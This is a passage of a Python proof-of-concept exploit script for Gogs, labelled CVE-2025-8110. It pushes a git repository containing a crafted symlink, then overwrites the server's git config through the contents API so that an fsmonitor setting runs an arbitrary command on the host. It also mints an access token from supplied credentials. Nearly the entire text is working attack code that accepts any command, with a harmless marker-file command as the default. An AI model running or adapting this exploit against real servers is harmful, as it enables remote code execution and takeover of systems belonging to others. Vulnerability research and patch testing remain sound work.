        os.makedirs("temp_exploit_repo")
    os.chdir("temp_exploit_repo")
    
    try:
        subprocess.run(["git", "init"], check=True)
        
        # Create a dummy file to commit first (optional, but good practice)
        with open("README.md", "w") as f:
            f.write("# POC Repo")
        subprocess.run(["git", "add", "README.md"], check=True)
        subprocess.run(["git", "commit", "-m", "Initial commit"], check=True)
        
        # Create the symlink using git hash-object
        # We want SYMLINK_FILENAME to point to TARGET_FILE
        print("[*] Creating symlink manually via git objects...")
        # 1. Get hash of the target path string
        # Note: echo -n is important to avoid newline
        proc = subprocess.run(["git", "hash-object", "-w", "--stdin"], input=TARGET_FILE.encode(), stdout=subprocess.PIPE, check=True)
        blob_hash = proc.stdout.decode().strip()
        
        # 2. Add to index as symlink (mode 120000)
        subprocess.run(["git", "update-index", "--add", "--cacheinfo", "120000", blob_hash, SYMLINK_FILENAME], check=True)
        
        # Verify the mode in the index
        proc_ls = subprocess.run(["git", "ls-files", "-s", SYMLINK_FILENAME], stdout=subprocess.PIPE, check=True)
        print(f"[*] Verified git index mode: {proc_ls.stdout.decode().strip()}")
        
        # 3. Commit
        subprocess.run(["git", "commit", "-m", "Add malicious symlink"], check=True)
        
        # 4. Push to remote
        # Construct URL with credentials
        # Handle protocol (http/https)
        protocol = REPO_URL.split("://")[0]
        rest = REPO_URL.split("://")[1]
        auth_repo_url = f"{protocol}://{USERNAME}:{PASSWORD}@{rest}"
        
        print(f"[*] Pushing to {REPO_URL}...")
        subprocess.run(["git", "remote", "add", "origin", auth_repo_url], check=True)
        subprocess.run(["git", "push", "-u", "origin", "master", "-f"], check=True)
        print("[+] Symlink pushed successfully.")
        
    except subprocess.CalledProcessError as e:
        print(f"[-] Git operation failed: {e}")
        sys.exit(1)
    finally:
        os.chdir("..")

def trigger_rce(rce_command, proxies=None):
    print(f"[*] Triggering RCE by overwriting '{SYMLINK_FILENAME}' via API...")
    print(f"[*] Command to execute: {rce_command}")
    
    # Construct malicious git config
    # We include standard core settings to avoid breaking git immediately
    # The fsmonitor is the key payload
    config_payload = f"""[core]
    repositoryformatversion = 0
    filemode = true
    bare = false
    logallrefupdates = true
    ignorecase = true
    precomposeunicode = true
    fsmonitor = "{rce_command}"
[remote "origin"]
    url = {REPO_URL}
    fetch = +refs/heads/*:refs/remotes/origin/*
"""
    
    # Base64 encode the content
    content_b64 = base64.b64encode(config_payload.encode()).decode()
    
    payload = {
        "content": content_b64,
        "message": "Trigger RCE",
        "branch": "master"
    }
    
    headers = {
        "Content-Type": "application/json",
        "Authorization": f"token {get_token()}" if False else None # We use Basic Auth
    }
    
    # Try to create a token first if Basic Auth fails or just use it
    token = create_token(proxies)
    if token:
        print(f"[+] Obtained token: {token}")
        headers["Authorization"] = f"token {token}"
        auth = None # Do not use basic auth if we have token
    else:
        print("[!] Could not create token, falling back to Basic Auth (which failed previously with 401)")
        auth = (USERNAME, PASSWORD)
    
    print(f"[*] Sending PUT request to {API_URL}")
    try:
        response = requests.put(API_URL, json=payload, auth=auth, headers=headers, proxies=proxies)
        
        print(f"[*] Response Status Code: {response.status_code}")
        print(f"[*] Response Body: {response.text}")
        
        if response.status_code == 500:
            print("[+] Received 500 Internal Server Error. This is EXPECTED if the exploit worked!")
            print("    The 'fsmonitor' command is executed when Gogs tries to run 'git add' internally.")
            print(f"    Check if the command '{rce_command}' was executed on the server.")
        elif response.status_code == 200 or response.status_code == 201:
            print("[-] Received 200/201. The file was updated. Check if RCE triggered.")
        else:
            print("[-] Unexpected response status.")
            
    except Exception as e:
        print(f"[-] Request failed: {e}")

def create_token(proxies=None):
    print("[*] Attempting to create an access token via API...")
    url = f"{TARGET_BASE_URL}/api/v1/users/{USERNAME}/tokens"
    auth = (USERNAME, PASSWORD)
    payload = {"name": f"exploit_token_{int(time.time())}"}
    
    try:
        response = requests.post(url, json=payload, auth=auth, proxies=proxies)
        if response.status_code == 201:
            return response.json().get("sha1")
        else:
            print(f"[-] Failed to create token. Status: {response.status_code}, Body: {response.text}")
            return None
    except Exception as e:
        print(f"[-] Token creation request failed: {e}")
        return None

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Gogs CVE-2025-8110 RCE Exploit")
    parser.add_argument("--command", default="touch /tmp/GOGS_RCE_SUCCESS_CVE_2025_8110", help="Command to execute on the server")
    parser.add_argument("--skip-setup", action="store_true", help="Skip git repo setup (use if already pushed)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (default: None)")
    args = parser.parse_args()

    proxies = None
    if args.proxy:
        proxies = {"http": args.proxy, "https": args.proxy}
        print(f"[*] Using proxy: {args.proxy}")

    if not args.skip_setup:
        setup_git_repo()
        # Wait a moment to ensure consistency
        time.sleep(2)
    
    rce_command = args.command
    # Escape double quotes for git config
    rce_command = rce_command.replace('"', '\\"')

    # For verification: Print the exact command being injected
    print(f"[*] Injected fsmonitor command: {rce_command}")

    trigger_rce(rce_command, proxies=proxies)
```

